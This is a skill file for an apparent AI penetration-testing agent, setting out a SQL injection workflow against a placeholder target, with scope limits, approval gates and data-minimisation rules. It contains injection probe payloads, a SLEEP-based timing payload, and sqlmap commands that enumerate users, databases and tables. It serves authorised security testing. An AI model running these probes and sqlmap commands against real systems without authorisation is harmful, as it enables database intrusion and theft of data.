---
name: web-sqli-injection
description: >-
  Method-first SQL injection workflow: map inputs, confirm with boolean and time
  differentials, fingerprint the DBMS, validate with sqlmap, and capture minimal evidence.
license: Proprietary
compatibility: XterFusion >=0.1; tools http_probe, arjun, sqlmap, ffuf, nuclei
allowed-tools:
  - http_probe
  - sandbox_cmd
  - arjun
  - ffuf
  - sqlmap
  - nuclei
metadata:
  tags: [web, sqli, injection, database]
  version: "1.0"
  category: web
---

# SQL Injection Playbook

Use this skill when a parameter, JSON field, cookie, or header looks like it reaches a SQL
query. Confirm with the smallest reproducible differential, capture evidence, and stop
escalation as soon as impact is proven. Never dump personal data when a `SELECT` count or
one synthetic row demonstrates the same impact.

## Scope and stop conditions
- Only test endpoints inside the approved scope and rate budget; high-risk adapters
  (sqlmap with dump/OS-shell) require an explicit approval decision.
- Baseline every input first; a WAF block page is not a vulnerability signal.
- Stop after: (1) stable boolean discrepancy, (2) DBMS/time side channel, or
  (3) a verifier can reproduce your evidence request/response pair.

## 1. Build the request baseline
```bash
http_probe(method="GET", path="/product", query={"id": "1"},
           headers={"Accept": "application/json"})
curl -i -sS -o baseline.txt -w '%{http_code} %{size_download} %{time_total}\n' \
  "https://target.example/product?id=1"
```
Record status, body length, body hash, and response time. Repeat three times so natural
jitter is known before you interpret timing differences.

## 2. Map every input
- Enumerate hidden parameters:
  `arjun -u "https://target.example/product" --stable --force`
- Fuzz path/query candidates while filtering the baseline size:
  `ffuf -u "https://target.example/product?FUZZ=1" -w wordlists/params.txt -mc all -fs <baseline-size>`
- Collect cookies, `X-Forwarded-*`, sorting/filter parameters, and JSON body fields —
  injection often hides in sort/order/filter keys rather than the visible id.

## 3. Differential confirmation
Compare paired requests that differ only by the payload. Good first probes (URL-encode
as needed): `'`, `"`, `\`, `1 AND 1=1`, `1 AND 1=2`, `1) AND 1=1-- -`.
Signals: SQL error strings, body-length delta, ordering change, or a stable time delta.

```bash
sqlmap -u "https://target.example/product?id=1" \
  --batch --smart --level=2 --risk=1 --technique=BEU \
  --banner --current-user --output-dir=.temp/sqli
```

## 4. Timing confirmation (only if boolean is ambiguous)
```bash
curl -sS -w '%{time_total}\n' "https://target.example/product?id=1" -o /dev/null
curl -sS -w '%{time_total}\n' "https://target.example/product?id=1%20AND%20SLEEP(3)" -o /dev/null
```
Require a repeatable >=2.5s delta across three runs, and ensure a non-injectable parameter
with the same payload does not show the same delta (server-wide latency control).

## 5. Fingerprint and enumerate carefully
```bash
sqlmap -u "https://target.example/product?id=1" --batch --dbms=mysql \
  --technique=T --current-db --dbs
sqlmap -u "https://target.example/product?id=1" --batch --dbms=mysql \
  --technique=T -D appdb --tables --threads=2
```
For dump requests, prefer `--count` or a single synthetic row first. Any bulk dump needs
data-minimization justification and a cleanup plan in the approval explanation.

## 6. Evidence and verification
- Keep the exact request (method, path, query, headers, cookies) and both paired
  responses; both must be reproducible by the verifier.
- Report: injection point, technique, DBMS/version evidence, impact class, and the
  smallest proof. Do not paste full tables or credentials into the report.
- A verifier pass needs one command line plus one expected observation, not a screenshot.

## Pitfalls
- Stored/cached responses can fake a length delta; bust the cache with a random
  parameter before concluding.
- Parameterized backends can still be injectable through identifiers (ORDER BY, table
  names); test those with allow-listed words, not SQL syntax.
- WAF 403/406 responses mean the payload was filtered, not that the app is safe.
